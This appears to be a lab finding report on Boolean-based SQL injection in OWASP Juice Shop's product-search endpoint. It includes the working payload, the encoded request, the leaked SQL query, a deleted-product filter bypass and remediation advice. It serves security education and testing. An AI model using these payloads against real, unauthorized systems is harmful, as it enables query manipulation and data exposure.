# SQLi-002 — Boolean SQL Injection in Product Search

## Summary

A crafted search parameter appears to alter the SQL logic used by the OWASP Juice Shop product-search endpoint.

A normal search term returns no matching products, while a Boolean-based SQL injection test returns a broad product list. Earlier malformed-input tests also triggered SQLite syntax errors and exposed the generated SQL query.

- **Vulnerability:** SQL Injection (Boolean-based)
- **Target:** OWASP Juice Shop (Local Lab)
- **Endpoint:** `GET /rest/products/search`
- **Parameter:** `q`
- **Database:** SQLite
- **Status:** Confirmed in local lab; impact verification ongoing
- **Severity:** Provisional — High

---

## 1. Description

The product-search endpoint accepts user input through the `q` parameter and searches product names and descriptions.

Testing revealed that specially crafted input could affect the SQL query's syntax and behavior.

A normal search returned an empty result set, while a Boolean logic test returned a broad list of products.

This behavior is consistent with SQL injection caused by unsafe construction of a SQL query using user-controlled input.

## 2. Endpoint

```http
GET /rest/products/search?q=test123 HTTP/1.1
Host: 127.0.0.1:42000
```

## 3. Baseline Test

**Input:**

```text
test123
```

**Observed response:**

- HTTP Status: `200 OK`
- Response status: `success`
- Data: Empty array

```json
{
  "status": "success",
  "data": []
}
```

This establishes the baseline behavior for a search term with no matching products.

## 4. SQL Injection Test

**Test input:**

```sql
')) OR 1=1--
```

**URL-encoded request:**

```http
GET /rest/products/search?q=%27%29%29%20OR%201=1-- HTTP/1.1
Host: 127.0.0.1:42000
```

### Observed response

- HTTP Status: `200 OK`
- Response status: `success`
- A broad product list was returned.
- The response contained product records with non-null `deletedAt` values.

## 5. SQL Query Disclosure

An earlier malformed-input test caused a SQLite syntax error and revealed the SQL query structure:
**Test input**
')

**Discovered**
```sql
SELECT * FROM Products
WHERE (
    (name LIKE '%INPUT%'
    OR description LIKE '%INPUT%')
    AND deletedAt IS NULL
)
ORDER BY name
```

The error response disclosed the generated SQL statement and SQLite error details.

## 6. Technical Explanation

The payload contains:

- `')` — attempts to close the existing SQL string and grouping.
- `OR 1=1` — introduces a condition that is always true.
- `--` — attempts to comment out the remaining SQL on the line.

If the input is interpreted as SQL rather than treated as literal search data, the Boolean condition may broaden the query's result set.

The observed response is consistent with successful query-logic manipulation.

## 7. Impact

The demonstrated impact includes:

- Manipulation of the product-search SQL query.
- Retrieval of a broad product result set despite a search term that normally returns no results.
- SQLite error disclosure revealing internal query structure.
- Potential bypass of the `deletedAt IS NULL` filter, subject to independent verification.

This finding currently demonstrates manipulation of the product-search query. It does not establish database-wide extraction, access to other tables, or server compromise.

### Deleted Product Filter Bypass

A product marked as deleted was tested using two requests:

1. Normal product-name search returned an empty result.
2. Boolean SQL injection returned the same product in the response.

This demonstrates that the injected search query can bypass the
application's intended deleted-product filtering condition.

The finding is confirmed in the local OWASP Juice Shop lab.

## 8. Root Cause

The likely root cause is unsafe SQL query construction in which user-controlled search input is concatenated into a SQL `LIKE` expression.

The implementation should be reviewed to confirm the exact cause.

## 9. Remediation

- Use parameterized SQL queries or prepared statements.
- Treat search input strictly as data, not executable SQL.
- Keep application filtering conditions outside user-controlled SQL fragments.
- Suppress detailed database errors and stack traces from client responses.
- Log database errors securely on the server.
- Add tests for quotes, parentheses, Boolean operators, and SQL comment syntax.

## 10. Evidence

| Evidence | Description |
|---|---|
| Baseline request | Normal search using `test123` |
| Baseline response | HTTP 200 with empty result array |
| Boolean injection request | Crafted `q` parameter |
| Injection response | Broad product list returned |
| SQLite error response | Error and generated SQL disclosed |
| Burp screenshot | Request and response captured in Repeater |

## 11. Responsible Testing

Testing was performed against an intentionally vulnerable OWASP Juice Shop instance running locally for educational and security research purposes.

No external production systems were targeted.
